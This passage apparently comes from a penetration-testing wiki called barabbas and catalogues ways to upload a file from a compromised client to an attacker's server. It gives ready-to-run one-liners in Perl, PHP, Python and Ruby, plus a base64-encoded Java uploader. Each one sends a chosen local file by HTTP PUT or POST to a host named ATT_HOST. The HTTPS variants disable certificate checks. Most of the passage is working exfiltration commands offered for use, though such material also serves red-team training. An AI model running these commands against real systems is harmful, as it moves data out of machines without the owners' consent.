ICAgICB9CiAgICAgICAgdHJ5IHsKICAgICAgICAgICAgSW5wdXRTdHJlYW0gaW5zdHJlYW07CiAgICAgICAgICAgIGludCByZXNjb2RlID0gKChIdHRwVVJMQ29ubmVjdGlvbikgdXJsY29ubikuZ2V0UmVzcG9uc2VDb2RlKCk7CiAgICAgICAgICAgIGlmICgocmVzY29kZSA+PSAyMDApICYmIChyZXNjb2RlIDw9IDIwMikpIHsKICAgICAgICAgICAgICAgIGluc3RyZWFtID0gKChIdHRwVVJMQ29ubmVjdGlvbikgdXJsY29ubikuZ2V0SW5wdXRTdHJlYW0oKTsKICAgICAgICAgICAgICAgIGludCBjOwogICAgICAgICAgICAgICAgU3RyaW5nIHJlc3BvbnNlID0gIiI7CiAgICAgICAgICAgICAgICB3aGlsZSAoKGMgPSBpbnN0cmVhbS5yZWFkKCkpID4gMCkgewogICAgICAgICAgICAgICAgICAgIHJlc3BvbnNlICs9IChjaGFyKSBjOwogICAgICAgICAgICAgICAgfQogICAgICAgICAgICAgICAgU3lzdGVtLm91dC5wcmludGxuKChyZXNwb25zZSkpOwogICAgICAgICAgICB9IGVsc2UgewogICAgICAgICAgICAgICAgaW5zdHJlYW0gPSAoKEh0dHBVUkxDb25uZWN0aW9uKSB1cmxjb25uKS5nZXRFcnJvclN0cmVhbSgpOwogICAgICAgICAgICB9CiAgICAgICAgICAgICgoSHR0cFVSTENvbm5lY3Rpb24pIHVybGNvbm4pLmRpc2Nvbm5lY3QoKTsKICAgICAgICB9IGNhdGNoIChJT0V4Y2VwdGlvbiBlKSB7CiAgICAgICAgICAgIGUucHJpbnRTdGFja1RyYWNlKCk7CiAgICAgICAgfQogICAgfQp9Ci8vIEVvRgo= | base64 -d > HttpPutFileUploadSelfSignedX509.java
```

**3. [CLIENT] compile source code**

```
javac HttpPutFileUploadSelfSignedX509.java
```

**4. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**5. [CLIENT] upload file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(java HttpPutFileUploadSelfSignedX509 $LFILE $URL;); echo "[*] REMOTE MD5 (SERVER): $res";
```

## `perl` (HTTP; HTTPS)

[https://linux.die.net/man/1/perl](https://linux.die.net/man/1/perl)

TESTED ON: Kali 2023.2

**NOTE**: uses `HTTP POST`

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(perl -e 'use Env; use Env qw(URL LFILE); use LWP::UserAgent; use HTTP::Request::Common; $ua=LWP::UserAgent->new(); $req=HTTP::Request::Common::POST($URL,Content_Type=>"form-data",Content=>[file=>[$LFILE]]); $res=$ua->request($req); print $res->content;'); echo "[*] REMOTE MD5 (SERVER): $(echo $res | sed -n 's/^.*(MD5 \(\S*\)).*$/\1/p')";
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_perl_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_perl_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(perl -e 'use Env; use Env qw(URL LFILE); use LWP::UserAgent; use HTTP::Request::Common; $ua=LWP::UserAgent->new(); $ua->ssl_opts(verify_hostname=>0); $ua->ssl_opts(SSL_verify_mode=>0); $req=HTTP::Request::Common::POST($URL,Content_Type=>"form-data",Content=>[file=>[$LFILE]]); $res=$ua->request($req); print $res->content;'); echo "[*] REMOTE MD5 (SERVER): $(echo $res | sed -n 's/^.*(MD5 \(\S*\)).*$/\1/p')";
```

## `php` (HTTP; HTTPS)

[https://linux.die.net/man/1/php](https://linux.die.net/man/1/php)

TESTED ON: Kali 2023.2

**NOTE**: uses `HTTP PUT`

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(php -r '$a=array("http"=>array("method"=>"PUT","content"=>file_get_contents(getenv("LFILE")))); $c=stream_context_create($a); $res=@file_get_contents(getenv("URL"),false,$c); echo $res;'); echo "[*] REMOTE MD5 (SERVER): $res";
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_php_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_php_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(php -r '$a=array("ssl"=>array("verify_peer"=>false,"verify_peer_name"=>false,),"http"=>array("method"=>"PUT","content"=>file_get_contents(getenv("LFILE")))); $c=stream_context_create($a); $res=@file_get_contents(getenv("URL"),false,$c); echo $res;'); echo "[*] REMOTE MD5 (SERVER): $res";
```

## `python` (HTTP; HTTPS)

[https://linux.die.net/man/1/python](https://linux.die.net/man/1/python)

TESTED ON: Kali 2023.2

**NOTE**: uses `HTTP PUT`
  - works for both Python 2 and Python 3

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(python -c 'from os import environ as e; import requests; url=e["URL"]; file=e["LFILE"]; r=requests.put(url,data=open(file,"rb")); print(r.text);'); echo "[*] REMOTE MD5 (SERVER): $res";
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_python_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_python_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(python -c 'from os import environ as e; import requests; url=e["URL"]; file=e["LFILE"]; r=requests.put(url,data=open(file,"rb"),verify=False); print(r.text);'); echo "[*] REMOTE MD5 (SERVER): $res";
```

## `ruby` (HTTP; HTTPS)

[https://linux.die.net/man/1/ruby](https://linux.die.net/man/1/ruby)

TESTED ON: Kali 2023.2

**NOTE**: uses `HTTP PUT`

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(ruby -e 'require "uri"; require "net/http"; uri=URI(ENV["URL"]); http=Net::HTTP.new(uri.host,uri.port); req=Net::HTTP::Put.new(uri.path); req.body=File.open(ENV["LFILE"],"r") {|io| io.read}; res=http.request(req); p res.body;'); echo "[*] REMOTE MD5 (SERVER): $res";
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_ruby_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/ul/barabbas_-_client_-_lang_-_ul_-_ruby_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export LFILE=testfile_200MB;
```

**3. [CLIENT] upload file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$LFILE;
echo "[*] LOCAL MD5 (CLIENT): $(md5sum $PWD/$LFILE | cut -d ' ' -f1)"; res=$(ruby -e 'require "uri"; require "net/http"; uri=URI(ENV["URL"]); https=Net::HTTP.new(uri.host,uri.port); https.use_ssl=true; https.verify_mode=OpenSSL::SSL::VERIFY_NONE; req=Net::HTTP::Put.new(uri.path); req.body=File.open(ENV["LFILE"],"r") {|io| io.read}; res=https.request(req); p res.body;'); echo "[*] REMOTE MD5 (SERVER): $res";
```